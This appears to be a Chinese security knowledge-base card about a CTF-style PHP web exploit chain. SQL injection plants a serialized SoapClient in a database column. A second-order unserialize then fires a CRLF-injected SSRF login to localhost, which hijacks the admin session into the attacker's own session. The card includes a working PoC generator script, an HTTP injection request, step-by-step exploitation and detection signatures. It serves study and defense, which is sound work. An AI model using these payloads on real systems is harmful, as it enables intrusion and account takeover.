---
id: web-php-deserialization-sqli-second-order-unserialize-soapclient-crlf-localhost-login
title: SQL 注入写入序列化 SoapClient 到数据列 → 页面二次 unserialize 触发 __call：user_agent CRLF 伪造 127.0.0.1 登录 POST（带攻击者 PHPSESSID），把 admin 会话写进自己会话
type: scenario
domain: web
path: web/php/deserialization
technique: sqli-second-order-unserialize-soapclient-crlf-localhost-login
tags:
- php
- deserialization
- soapclient
- sqli
- crlf
- ssrf
- session
- second-order
- localhost
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1471
  verified_at: '2026-12-21T13:08:41+08:00'
  notes: 已对照原文及截图核对：showmess() 的 unserialize 取 row 第 3 列与 mood 调用 getcountry 触发 __call、insert 反引号成对替换 SQL 注入写入 0x 十六进制序列化 SoapClient、非 WSDL 模式 uri 拼入 SOAPAction 而 user_agent CRLF 可注入完整 POST 头与体（User-Agent 在 Content-Type 之前）、allow_diff_ip=0 仅 127.0.0.1 登录且 get_ip() 取 REMOTE_ADDR、以攻击者 PHPSESSID 完成本机登录并写回会话，机制与 PoC 均与原文一致；未本机复跑；frontmatter 无 sources/source_url。
url: /docs/web/php/deserialization/web-php-deserialization-sqli-second-order-unserialize-soapclient-crlf-localhost-login/
draft: false
kb_aliases:
- 二次反序列化 SoapClient
- SQLi 写入序列化对象 二次 unserialize
- SoapClient CRLF 伪造登录 POST
- SSRF 本机登录 admin 会话
- user_agent CRLF 控制 POST body
- 数据列 unserialize SoapClient
---

## 一句话结论

应用对数据库里取出的序列化串做二次 `unserialize()`：攻击者先用 SQL 注入把 `O:10:"SoapClient":…`（以 0x 十六进制字面量）写进数据列，页面读出后 `unserialize()` 并调用不存在的 `$mood->getcountry()` 触发 `SoapClient::__call` 发起 SOAP 请求；在序列化对象的 `user_agent` 里注入 `\r\n` 拼出完整 `Content-Type`/`Cookie`/`Content-Length` 与 POST 体，SSRF 到 `http://127.0.0.1/index.php?action=login`，用已恢复的 admin 口令与本人会话里已知的验证码完成“本机登录”，把 admin 登录态写入攻击者自己的 PHPSESSID，从而解锁仅本机/管理员可用的功能。

## 原理

- **二次反序列化入口**：`showmess()` 执行 `select username,signature,mood,id from ctf_user_signature where userid = $this->userid order by id desc`，循环中 `$mood = unserialize($row[2]); $country = $mood->getcountry(); $ip = $mood->ip; ...`。`mood` 列的内容来自用户通过 publish 写入的签名数据；把该列写成合法序列化对象后，`unserialize()` 重建对象，随后调用的 `getcountry()` 在 SoapClient 上不存在，触发 `SoapClient::__call`。
- **把序列化串写进库**：publish 的 `insert()` 虽有 addslashes，但存在“反引号成对替换成单引号”的 SQL 注入（`signature=aaa`,0x<hex>)#`）：十六进制字面量直接落入第 4 个值（mood）列，`#` 注释掉剩余 SQL。把 `serialize(new SoapClient(...))` 的字节转 `0x…` 即完成投放；之后访问 `index.php?action=index` 触发 showmess()。
- **SoapClient 请求构造链路**：非 WSDL 模式 `new SoapClient(null, ['location'=>'http://127.0.0.1/index.php?action=login', 'uri'=>'aaab', 'user_agent'=>...])`；`__call` → `do_soap_call` → `do_request` → `__doRequest` → `make_http_soap_request`。`uri` 会被拼进带引号的 `SOAPAction:` 头（也能 CRLF，但改不了 Content-Type）；`user_agent` 被原样拼进 `User-Agent:` 头，且该头在 `Content-Type` 之前，因此在其值里放 `\r\n` 就能提前结束头块、注入新的 `Content-Type: application/x-www-form-urlencoded`、`X-Forwarded-For`、`Cookie`、`Content-Length`、空行与任意 POST 体。
- **为什么要 SSRF 本机**：admin 关闭了 `allow_diff_ip`（`allow_diff_ip=0`），登录只允许 `127.0.0.1`；`get_ip()` 直接返回 `$_SERVER['REMOTE_ADDR']`（伪造 X-Forwarded-For 无效）。SoapClient 由服务端自身进程发请求，`REMOTE_ADDR` 天然是 127.0.0.1。
- **为什么登录态落到攻击者会话**：注入的 `Cookie: PHPSESSID=<攻击者自己的会话>` 指定服务端用攻击者的 session 处理这次登录；验证码比对的也是该 session 里保存的 code（攻击者自己能触发拿到），所以验证码校验通过；登录成功后 `$_SESSION` 写入 admin 登录标记，攻击者刷新浏览器（带同一 PHPSESSID）即为 admin。
- **前置数据**：admin 账号与口令来自同一 SQL 注入读 `ctf_users`（`select * from ctf_users where is_admin<>0;` 定位 admin 行，md5 哈希反查恢复明文）；注册/登录还要先过 MD5 前缀验证码。

## 触发条件

- 存在可控 SQL 注入能把任意字节写入稍后会被 `unserialize()` 的列（如 insert 反引号成对替换 → 0x 十六进制字面量）。
- 反序列化后代码调用对象上不存在的方法（触发 `SoapClient::__call`）。
- PHP 启用 Soap 扩展，SoapClient 原生类可用。
- 目标限制“仅本机/仅管理员”的功能依赖 `REMOTE_ADDR` 判断；攻击者已拿到 admin 口令与本人会话验证码。
- 应用用同一 Session 校验验证码与登录态（SSRF 登录请求带攻击者 PHPSESSID 才能让验证码匹配并把状态写回攻击者会话）。

## 利用步骤

1. 注册并登录普通账号（先过 MD5 前缀验证码），保存自己的 PHPSESSID 与登录验证码 code。
2. 用发布处 SQL 注入读 `ctf_users` 中 `is_admin<>0` 的 admin 行，MD5 哈希反查得 admin 明文口令。
3. 本地生成序列化 SoapClient：`location` 指向 `http://127.0.0.1/index.php?action=login`，`user_agent` 用 `^^` 占位换行拼出 `Content-Type: application/x-www-form-urlencoded`、`X-Forwarded-For: 127.0.0.1`、`Cookie: PHPSESSID=<攻击者会话>`、`Content-Length`、空行和 body `username=admin&password=<admin口令>&code=<code>`；`str_replace('^^', "\r\n", serialize($b))` 后 `bin2hex`。
4. 把 `0x<hex>` 作为 signature 注入值提交：`signature=aaa`,0x<hex>)#&mood=1`，写入 `ctf_user_signature.mood` 列。
5. 访问 `index.php?action=index` 触发 `showmess()` 的 `unserialize($row[2])` 与 `$mood->getcountry()` → SoapClient 发本机 SOAP 请求完成 admin 登录。
6. 刷新攻击者浏览器（PHPSESSID 不变）即为 admin；原文由此解锁上传功能（后续上传 webshell 见关联卡）。

## PoC

生成序列化 SoapClient（原文代码，变量名 / 人工换行标记按原文）：

```php
<?php
$target = 'http://127.0.0.1/index.php?action=login';
$post_string = 'username=admin&password=<ADMIN_PWD>&code=<CAPTCHA_CODE>';
$headers = array(
    'X-Forwarded-For: 127.0.0.1',
    'Cookie: PHPSESSID=<ATTACKER_PHPSESSID>'
);
$b = new SoapClient(null, array(
    'location' => $target,
    'user_agent' => 'test^^Content-Type: application/x-www-form-urlencoded^^'
        . join('^^', $headers) . '^^Content-Length: '
        . (string)strlen($post_string) . '^^^^' . $post_string,
    'uri' => 'aaab'
));
$aaa = serialize($b);
$aaa = str_replace('^^', "\r\n", $aaa);
echo bin2hex($aaa);
?>
```

投放到数据库（经 publish 的 insert 反引号注入）：

```http
POST /index.php?action=publish HTTP/1.1
Host: <target>
Cookie: PHPSESSID=<ATTACKER_PHPSESSID>
Content-Type: application/x-www-form-urlencoded

signature=aaa`,0x4f3a31303a22536f6170436c69656e74...7d)%23&mood=1
```

随后 `GET /index.php?action=index` 触发反序列化与 SSRF。

## 变体与关联

- [[web-generic-sqli-preg-replace-backtick-pairing-insert-injection]]：上游 SQL 注入（addslashes + 反引号成对替换 → 0x 字面量），本卡是其“写入序列化 SoapClient → 二次反序列化 → SSRF”的下游利用。
- [[web-php-native-class-soapclient-call-ssrf-crlf]]：同原语（SoapClient 反序列化 + user_agent CRLF SSRF），但那卡入口是直接 `unserialize($_GET[...])`、目标是伪造 XFF/Cookie 访问内网接口；本卡是 SQLi 写库后由页面 `showmess()` 对库内容二次反序列化，且目标是用本机 SOAP 请求完成 admin 登录并把会话写回攻击者 PHPSESSID。
- [[web-php-deserialization-session-soapclient-crlf-ssrf]]、[[web-php-deserialization-soapclient-useragent-crlf-request-splitting-get]]：其它入口/目标的 SoapClient CRLF 变体。
- [[ctf-web-sqli-unserialize-data-column-union-inject-ssrf-file-flag]]：SQL 注入写序列化数据列再 unserialize 的另一应用（curl file:// 读源码）。
- 变体：被反序列化的字段换成 session/profile 等任何取自 DB 的列；`user_agent` CRLF 亦可注入 XFF/Cookie/任意 body；无“调用不存在方法”时需另找触发 `__call`/`__toString` 的点。

## 检测与防御

- 防御：不对数据库/用户来源的字符串做 `unserialize()`（用 JSON；必须用时 `allowed_classes` 白名单，禁止 SoapClient 等原生类）；SQL 参数化修复 insert 注入；禁用不必要的 Soap 扩展。
- 防御：敏感操作不要只靠 `REMOTE_ADDR`，加再认证/一次性 token；admin 强口令；验证码校验与 SSRF 组合时注意“同会话登录即写入会话”的风险。
- 检测：参数出现 `4f3a31303a22536f6170436c69656e74`（`O:10:"SoapClient"` 的 hex）或原始 `O:10:"SoapClient"`；SQL 注入含 `aaa`,0x…)#`；应用进程向 127.0.0.1 自身发 SOAP POST，`User-Agent`/`SOAPAction` 中出现 CRLF 注入头与 `application/x-www-form-urlencoded`；同一 PHPSESSID 由普通用户变 admin。
